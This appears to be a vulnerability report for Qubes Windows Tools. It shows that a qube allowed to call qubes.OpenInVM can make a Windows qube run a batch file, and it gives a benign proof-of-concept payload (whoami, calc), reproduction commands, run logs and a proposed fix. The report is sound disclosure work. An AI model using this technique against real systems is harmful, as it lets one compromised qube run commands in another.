### Qubes OS release

Qubes OS 4.3.2 (`qubes-windows-tools` 4.3.0-1 from current-testing)

### Brief summary

A compromised qube that may open files in a Windows qube with the optional Qubes Windows Tools can run commands in that other qube by sending it a batch file to open. A document needs an exploit in its viewer to run code, but a batch file needs none. The default policy asks the user before such a call to an existing qube, and the prompt doesn't show the file name. I tested this with Windows 11 and a policy rule that allows the call: the batch file ran.

### Steps to reproduce

1. Install Qubes Windows Tools 4.3.0-1 in a Windows 11 qube (`win11` here).
2. In dom0, let a Fedora qube (`fedora` here) call `qubes.OpenInVM` on it. Add this line to `/etc/qubes/policy.d/30-user.policy`:

   ```
   qubes.OpenInVM * fedora win11 allow
   ```

3. In `fedora`, create `payload.bat` with these lines and CRLF line endings:

   ```bat
   @echo off
   whoami > C:\Users\Public\payload-ran.txt
   start calc.exe
   ```

4. Create a text file, `notes.txt`, with one line of text.
5. Open both files in `win11`, one after the other:

   ```sh
   qvm-open-in-vm win11 payload.bat
   qvm-open-in-vm win11 notes.txt
   ```

### Expected behavior

Executable and script types are refused rather than executed, and accepted files are placed inside their temporary directory.

### Actual behavior

The batch file ran in `win11`. Calculator started, and the marker file held the output of `whoami`:

```text
--- fedora: qvm-open-in-vm win11 payload.bat
--- win11 while the request is open
CalculatorApp  pid=3524   started=14:24:57 title=''
[...]
marker payload-ran.txt: host\user
```

The text file opened in Notepad. The window title shows the name of the temporary directory joined to the file name, with no `\` between them:

```text
Notepad        pid=5032   started=14:25:49 title='73f794bb-8b87-4efb-a716-6366f82fbf6bnotes - Notepad'
```

### Additional information

`vm-file-editor.exe` saves the file under the name that the caller sends and asks the Windows shell to open it ([call](https://github.com/QubesOS/qubes-core-agent-windows/blob/02d51a15f681ffc9207e2c02d823126c672c105d/src/qubes-rpc-services/vm-file-editor/vm-file-editor.c#L253-L266)). It joins the directory and the name [without a separator](https://github.com/QubesOS/qubes-core-agent-windows/blob/02d51a15f681ffc9207e2c02d823126c672c105d/src/qubes-rpc-services/vm-file-editor/vm-file-editor.c#L150).

The Linux agent saves received files without execute permission. On Xfce, desktop entries can still run (QubesOS/qubes-core-agent-linux#715).

I tested a batch file and a text file in Windows 11. A `.exe` ran only when I tested `vm-file-editor.exe` under Wine, outside Qubes OS ([trace](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/d99ad3fbd31c8735d513987f80ec8c77890721b6/traces/49-wine10-win64-qwt-openurl-openinvm-pipe-and-gui.txt)).

The [default policy](https://github.com/QubesOS/qubes-core-admin/blob/16d5a7333423497c0dcfd4ced50a69e958b0743b/qubes-rpc-policy/90-default.policy#L48-L49) allows a call to a new disposable without a prompt. The file then runs in that disposable.

Proposed fix: QubesOS/qubes-core-agent-windows#21. The maintainer proposes there to open files without an approved handler in a text editor instead of refusing them.

The fold shows the log of the run without the fix, from the hash of the tested program to the Notepad window of the text file. In it I replaced the names of my two test qubes with `fedora` and `win11` and shortened the name of the marker file. Each `[...]` marks lines I left out. The first hides the shell output that created and listed the two files. The second hides three lines that the test tool printed while it took a screenshot. The whole log and the screenshots are in the [test record](https://github.com/faycalbaklouti/qubes-os-security-lab/blob/0d5031a459726f832f57aa89424d7d95289a023d/proofs/QubesOS__qubes-core-agent-windows__21/README.md).

<details><summary>Run log: Qubes Windows Tools 4.3.0-1 without the fix in Windows 11, two files opened from a Fedora qube</summary>

```text
vm-file-editor.exe sha256: b697880d6a25251223b3c21157140e17d46c33d9af97437184f24a3bec2759ca
[...]
--- fedora: qvm-open-in-vm win11 payload.bat
--- win11 while the request is open
CalculatorApp  pid=3524   started=14:24:57 title=''
cmd            pid=8776   started=14:25:21 title=''
marker payload-ran.txt: host\user
[...]
CalculatorApp  pid=3524   started=14:24:57 title=''
cmd            pid=1752   started=14:25:47 title=''
marker payload-ran.txt: host\user
killed test processes and removed markers
qvm-open-in-vm exit code: 0
content now:
@echo off
whoami > C:\Users\Public\payload-ran.txt
start calc.exe
--- fedora: qvm-open-in-vm win11 notes.txt
--- win11 while the request is open
Notepad        pid=8412   started=14:25:49 title=''
Notepad        pid=5032   started=14:25:49 title='73f794bb-8b87-4efb-a716-6366f82fbf6bnotes - Notepad'
```

</details>

Models used: finding by unknown, verification by Claude Opus 5.5, review by GPT 6.3 Astra, Gemini 4 Neon and Claude Opus 5.5, text by Claude Fable 5.2 and Claude Opus 5.5, Expected behavior sentence by Gemini 4 Carbon, title by Claude Opus 5.5.

Written with AI assistance.
